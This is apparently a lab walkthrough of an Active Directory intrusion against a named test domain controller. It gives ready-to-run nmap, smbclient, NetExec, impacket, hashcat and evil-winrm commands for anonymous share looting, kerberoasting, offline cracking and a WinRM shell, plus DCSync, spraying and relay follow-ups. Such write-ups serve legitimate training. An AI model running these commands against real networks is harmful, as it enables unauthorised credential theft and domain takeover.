# IP-only → Domain Shell — Black-Box Field Notes

> One IP, no creds. Each step: **what the tool is → what the flags do → why now**.
> Lab: `10.0.16.216` / `DRY.MARTINI.BARS` (DC01).

## The loop

```
PROBE → IDENTIFY SERVICE → TRY its obvious misconfig → GET ARTIFACT (share/cred/hash/session) → REPEAT
```

AD chain in this lab: **anon share → leaked cred → kerberoast → offline crack → WinRM shell**.
You never guess the next step — the last output tells you which door exists.

## Toolbox

| Tool | What it is | Use |
|---|---|---|
| `nmap` | Port scanner + service/version fingerprint + NSE scripts | Find what's listening |
| `smbclient` | Samba's SMB client (same protocol as Windows file sharing) | Browse/read shares |
| `nxc` (NetExec) | Multi-protocol toolkit (`smb`,`ldap`,`winrm`,`rdp`,`mssql`) | Validate creds, enum, exec |
| `enum4linux-ng` | Wrapper over SMB/RPC tools | One-shot anon enum |
| `impacket-*` | Python Windows/AD protocol library | lookupsid, kerberoast, secretsdump |
| `rpcclient` / `ldapsearch` | Samba RPC client / LDAP CLI | Enum users/groups |
| `hashcat` | Offline password cracker | Crack recovered hashes |
| `evil-winrm` | WinRM interactive shell | Shell + upload/download |
| `kerbrute` | Kerberos user-enum/spray | Valid usernames, no lockout |
| `certipy` / `bloodhound-python` | AD CS attacks / attack-path mapper | Post-shell escalation |

---

## 1. You have the IP — what is it?

**Why first:** you can't pick an attack until you know the OS, services and domain. nmap gives that with zero creds. Everything later branches off this output.

```bash
nmap -sC -sV 10.0.16.216 -oN nmap.txt
```
- `-sC` — default NSE scripts (SMB signing, RDP cert, LDAP domain…) — this is what leaked the domain name.
- `-sV` — banner/version detection.
- `-oN` — save normal output so you don't rescan.

Optional full sweep: `nmap -p- --min-rate 5000 -T4 10.0.16.216` — all 65,535 ports, fast and noisy.
**Gotcha:** the `-p-` sweep reported 88/389/5985 as *filtered* while they were open (rate limiting). Never replace `-sC -sV` with it — use the full scan for discovery, the version scan for truth.

**Reading it:** 53/88/389/445/464/3268/9389 → Domain Controller. `5985` → WinRM door. `signing enabled but not required` → relay candidate. RDP cert CN gave `DC01.DRY.MARTINI.BARS`.

**Next:** 445 is open → try SMB with no creds.

## 2. SMB null session

**Why now:** before any username exists, spray/roast are impossible; anonymous SMB needs nothing, has no lockout risk, and non-standard shares are where humans drop notes.

```bash
smbclient -L //10.0.16.216/ -N              # -L list shares, -N no password
smbclient //10.0.16.216/notes -N            # then: ls ; get notes.txt
```
Non-interactive: `printf 'ls\nget notes.txt\nquit\n' | smbclient //10.0.16.216/notes -N`

**Reading it:** `ADMIN$ C$ IPC$ NETLOGON SYSVOL` = normal DC. `notes` = odd → jackpot. It held `mprice:*martini*`.

Alternatives: `enum4linux-ng -A 10.0.16.216`, `nxc smb 10.0.16.216 -u '' -p '' --shares`.

**Next:** cred in hand → prove it's real.

## 3. Validate the leaked cred

**Why now:** a note can be stale or a decoy; a wrong cred poisons the whole chain. SMB is the baseline domain-auth check (works for any domain user, unlike WinRM).

```bash
nxc smb 10.0.16.216 -u mprice -p '*martini*'
```
- `smb` — module (NTLM logon over 445). **Quote passwords containing `*`** — the shell would glob-expand them.

**Reading it:** `[+]` = valid user. `(signing:False)` = relay surface. No `(Pwn3d!)` = not local admin.

**Next:** valid user, not admin → enumerate.

## 4. Enumerate users/groups

**Why now:** roasting/spraying needs a username list. We only have `mprice`; enum reveals service accounts (roast targets) we'd never guess.

```bash
impacket-lookupsid 'mprice:*martini*@10.0.16.216'    # domain/user:pass@host
```
Talks MS-LSARPC and walks RIDs (500, 501, …) to resolve names — no base-DN guessing.

**Reading it:** every `SidTypeUser` line is a candidate; `ATHENA_SVC` smells like a service account.

Alternatives: `rpcclient -U 'DOMAIN/user%pass' 10.0.16.216 -c 'enumdomusers'`, `nxc ldap 10.0.16.216 -u ... -p ... --users --groups`, `ldapsearch -x -H ldap://10.0.16.216 -D ... -w ... -b 'DC=...'`.

**Next:** check that service account for an SPN.

## 5. Kerberoasting

**Why now:** any account with an SPN gets a TGS encrypted with its password key — request it, crack offline. No lockout, no failed-login noise. **Why not spray:** lockout risk and noise; only spray after checking `--pass-pol`.
**Requirement:** no SPN → no ticket. Account with `DONT_REQ_PREAUTH` → **AS-REP roast** instead (`GetNPUsers -request`).

```bash
impacket-GetUserSPNs 'dry.martini.bars/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
```
- `-request` — actually fetch the ticket (without it you just get a list).
- `-outputfile` — save the `$krb5tgs$` line.
- `-aes` only if the account is AES-only (RC4 cracks faster).

**Reading it:** `ATHENA_SVC`, SPN `HTTP/athena.dry.martini.bar`, and **member of `Remote Management Users`** → cracking this = WinRM shell. `LastLogon <never>` = dormant = weak password.
Hash `$krb5tgs$23$...`: etype **23 (RC4)** → hashcat mode `13100`.

**Next:** crack it.

## 6. Crack offline

**Why offline:** no lockout, no DC logs — 14M guesses locally. Never brute online what you can crack offline.

```bash
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.txt --show        # recovered passwords
```
- `-m 13100` — Kerberos TGS-REP etype 23. `-a 0` — straight dictionary (`-a 3` brute, `6/7` hybrid).
- Order: hash file, then wordlist. `--force` only if the backend complains.

**Result:** `ATHENA_SVC : 1dirtymartini`.

Mode cheat sheet: `13100` TGS-RC4 · `18200` AS-REP-RC4 · `7500` preauth · `5600` NetNTLMv2.

**Next:** use the door the account is allowed through.

## 7. WinRM shell

**Why WinRM:** `GetUserSPNs` already showed the account in `Remote Management Users`, and nmap showed 5985 open — the door matches the artifact. No gamble.

```bash
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini'                     # (Pwn3d!) = exec rights
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'                 # interactive; -S https, -H hash
```
**Gotcha:** default `cmd` shell failed with `no 'Invoke' rights` — `--shell-type powershell` worked. Local `evil-winrm` was broken (silent rc=1), so confirm with `nxc winrm` first. Fallbacks: `impacket-wmiexec/psexec/smbexec`, `nxc smb -X` if SMB admin.

**Verify, don't assume:** `whoami`, `hostname`, `whoami /groups`.

**Result:** `dry\athena_svc` on `DC01`.

## 8. After the shell

```powershell
whoami /groups ; whoami /priv
net user athena_svc /domain
net group "Domain Admins" /domain
dir C:\Users
```
Easy wins:
```bash
impacket-secretsdump 'DRY.MARTINI.BARS/athena_svc:1dirtymartini'@10.0.16.216     # DCSync if admin
certipy find -u athena_svc@DRY.MARTINI.BARS -p '1dirtymartini' -dc-ip 10.0.16.216
bloodhound-python -u athena_svc -p '1dirtymartini' -d DRY.MARTINI.BARS -ns 10.0.16.216 -c all
```
Open threads: user `athena.t0`, SMB relay (`signing:False`), and `HTTP/athena.dry.martini.bar` implies a web service elsewhere.

## 9. Branching when a step fails

| Dead end | Next attempt | Why |
|---|---|---|
| No null SMB shares | `enum4linux-ng`, anon `ldapsearch -x -H ldap://10.0.16.216 -s base` | LDAP root naming context often unauthenticated |
| No usernames | `kerbrute userenum -d DRY.MARTINI.BARS --dc 10.0.16.216 users.txt` | Kerberos answers differently for valid users, no lockout |
| Usernames, no creds | `nxc ldap 10.0.16.216 --pass-pol` → then spray `--continue-on-success` | Check lockout threshold first or you lock everyone out |
| Creds, no roast hits | AS-REP roast, SYSVOL GPP passwords, LDAP descriptions | Different misconfig → different crackable hash |
| No WinRM | `nxc rdp`, `impacket-wmiexec/psexec/smbexec`, MSSQL:1433 | Match the service actually open |
| Signing not required | Responder / ntlmrelayx + coercion | Relay only works without signing |
| Kerberos auth errors | `USER@DOMAIN` format, sync clock | 5-min skew kills Kerberos |

## Cheat sheet

```bash
nmap -sC -sV 10.0.16.216 -oN nmap.txt
smbclient -L //10.0.16.216/ -N
smbclient //10.0.16.216/notes -N                     # ls ; get notes.txt
nxc smb 10.0.16.216 -u mprice -p '*martini*'
impacket-lookupsid 'mprice:*martini*@10.0.16.216'
impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'
```

## Lab trace

```
10.0.16.216 (DC01, DRY.MARTINI.BARS)
 → nmap -sC -sV ........ AD DC; 445/389/88/3389/5985; signing not required
 → smbclient -L -N ..... non-standard share "notes"
 → smbclient notes ..... notes.txt: mprice:*martini*
 → nxc smb ............. mprice valid, not admin
 → lookupsid ........... mprice, athena.t0, ATHENA_SVC
 → GetUserSPNs ......... ATHENA_SVC SPN HTTP/athena...; Remote Management Users
 → hashcat -m 13100 .... 1dirtymartini
 → nxc winrm ........... Pwn3d!
 → nxc winrm -x whoami . dry\athena_svc @ DC01
```
